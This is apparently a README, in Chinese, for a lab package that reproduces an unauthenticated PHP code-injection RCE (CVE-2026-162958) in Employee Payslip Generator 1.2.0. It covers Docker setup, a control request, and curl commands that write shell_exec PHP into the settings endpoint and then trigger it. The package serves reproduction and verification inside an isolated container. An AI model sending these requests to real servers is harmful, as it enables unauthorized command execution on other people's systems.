# Employee Payslip Generator 1.2.0 漏洞复现交付

SourceCodester Employee Payslip Generator with Sending Mail 1.2.0（官方分发包 `php-pess`）的
CVE-2026-162958 未认证代码注入导致远程命令执行（`classes/SystemSettings.php` 的
`update_settings_info()` `content[]` 参数）最小复现镜像与证据。

## 交付内容

- `MANIFEST.json` —— 交付契约（镜像 digest、外部 tar 的 sha256/字节数、CVE 条目与证据绑定）
- `poc/cve-2026-162958.py` —— 单文件自包含 PoC（标准库，无第三方依赖；末行 `REPRO_VERDICT: ...`）
- `evidence/CVE-2026-162958.pcap` —— 本次验证的真实抓包（含本次 nonce，见 `evidence/SHA256SUMS` / `MAP.tsv`）
- `REPORT-CVE-2026-162958.md` —— 复现报告（结论、源码依据、对照、边界）
- `docs/CVE-2026-162958-nvd-candidates.md` —— 本轮扩展检索候选文档（selected=0，见报告 §7）
- 外部镜像 tar：**不在本交付目录内**，放在外部 tar 目录（如 `docker_tar/` 等交付人指定目录），
  文件名以 `*.tar` 自发现；其 sha256 与字节数以 `MANIFEST.json` 的 `image.tar_sha256` /
  `image.tar_bytes` 为准。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162958 | PASS | 203 | evidence/CVE-2026-162958.pcap | poc/cve-2026-162958.py | REPORT-CVE-2026-162958.md | 未认证 POST /classes/SystemSettings.php?f=update_settings 写 content[about]=PHP，GET /about.php 执行 shell_exec('id') 回显 uid=33(www-data)；content[welcome] 经首页同样执行；良性 HTML 对照无执行 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入与启动

```bash
# 1) 导入镜像 tar（tar 位于交付目录之外的目录；文件名由交付人提供）
docker load -i <tar>
# 2) 找到镜像（版本标签 1.2.0）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.2.0$' | head -1)
# 3) 启动（-P 每次重新分配随机宿主端口，必须 docker port 现查）
CID=$(docker run -itdP "$IMG")
docker port "$CID" 80/tcp
# 4) 等待就绪（entrypoint 需初始化 MariaDB 与导入 pess_db）
until curl --noproxy '*' -fs "http://127.0.0.1:<宿主端口>/" | grep -q "XYZ Company Inc."; do sleep 1; done
```

- 容器内服务：Apache 2.4 + PHP 8.2（端口 80）+ MariaDB（仅 loopback）。
- 应用部署在 docroot `/`；上游 `initialize.php` 的 `base_url` 常量仍是 `http://localhost/php-pess/`，
  页面的插件静态资源由此拼接、在随机端口下不会加载（不影响漏洞端点）。
- 默认数据库：`pess_db`，`root@localhost` 空口令（上游 `initialize.php` 硬编码的 XAMPP 默认值）。
- 应用目录 `/var/www/html` 对 web 用户（www-data）可写——上游设置页 `file_put_contents()` 写
  `about.html` / `welcome.html` 依赖这一点；不要改回只读，否则漏洞不成立（与上游部署一致）。
- 容器**不要**加 `--privileged` / `--cap-add` / `--device` / `--network host`；`-P` 默认发布到宿主
  所有接口，默认口径/口令弱，**严禁暴露公网或不可信网络**，用完 `docker rm -f "$CID"`。

## 一键验证

```bash
PORT=<宿主端口>
# 对照：写普通 HTML（未认证）-> 原样输出，不执行
curl --noproxy '*' -sS -X POST "http://127.0.0.1:$PORT/classes/SystemSettings.php?f=update_settings" \
  --data-urlencode 'content[about]=<p>PING</p>'
curl --noproxy '*' -sS "http://127.0.0.1:$PORT/about.php" | grep -o PING
# 触发：写 PHP -> about.php 执行 id
curl --noproxy '*' -sS -X POST "http://127.0.0.1:$PORT/classes/SystemSettings.php?f=update_settings" \
  --data-urlencode 'content[about]=<?php echo "RCE:".shell_exec("id"); ?>'
sleep 3   # 见「已知现象」opcache
curl --noproxy '*' -sS "http://127.0.0.1:$PORT/about.php" | grep -o 'RCE:[^<]*'
```

若使用验证器（自动抓包并回写 MANIFEST）：

```bash
bash $KIT/scripts/repro-verify.sh poc/cve-2026-162958.py \
    --target "http://127.0.0.1:$PORT" --cve CVE-2026-162958 \
    --capture-port "$PORT" --update-manifest --project .
```

## 已知现象（不是镜像坏了）

- **opcache 刷新延迟**：Debian PHP 默认 `opcache.revalidate_freq=2`，写入 `about.html` /
  `welcome.html` 后最长约 2 秒才会被 `include` 读到新内容；立刻请求可能仍返回旧页面。PoC 已用
  轮询（每 0.5s）处理；手工验证时 `sleep 3` 即可。
- **页面静态资源 404 / 样式缺失**：由上游 `base_url=http://localhost/php-pess/` 导致，与实际端口
  不一致，纯外观问题。
- 首次启动需数秒初始化 MariaDB 并导入 `database/pess_db.sql`；`HEALTHCHECK` 只探 TCP 80，
  就绪请以首页出现 `XYZ Company Inc.` 为准。
- `admin/inc/sess_auth.php` 的未登录跳转只 echo `<script>` 不 `exit`，未登录访问 `admin/index.php`
  仍会看到管理区 HTML（上游代码固有行为，与本 CVE 判定无关）。
- Apache error log 有 `AH00558 Could not reliably determine the server's fully qualified domain name`
  警告，属正常提示。

## 镜像瘦身审计摘要

- profile：`repro-rebuild`（role=`repro`）
- before_bytes：684,555,256（初始构建：完整 `mariadb-server` + 默认推荐包 + 未清缓存）
- after_bytes：408,950,609（最终交付镜像）
- methods：`slim-base-image(debian:bookworm-slim)`、`no-install-recommends`、`same-layer-apt-cleanup`、
  `mariadb-server-core(替代 mariadb-server)`、`drop-docs-man-locale-info`
- 精确数字与 digest 绑定见 `MANIFEST.json` 的 `image.slimming`（`verified_digest` 必须等于
  `image.digest`）。

## 本环境能证明什么 / 不能证明什么（边界）

- 能证明：未认证 POST `classes/SystemSettings.php?f=update_settings` 的 `content[]` 键值被直接
  写成 `base_app/<key>.html`，随后 `about.php` / 首页 `include` 执行其中 PHP 代码；对照写入普通
  HTML 不执行；`shell_exec("id")` 回显 `uid=33(www-data)`。
- 未证明：`content[]` 的 `../` 路径穿越写盘、`$_FILES['img']` 上传分支、admin 登录后的正常设置
  流程；未在真实外部主机/公网环境测试。
- 该镜像只用于复现本 CVE，不宣称是完整产品环境（未装 php-gd 等可选扩展）。
- 扩展检索本轮 selected=0（详见 `REPORT-CVE-2026-162958.md` §7 与
  `docs/CVE-2026-162958-nvd-candidates.md`）。
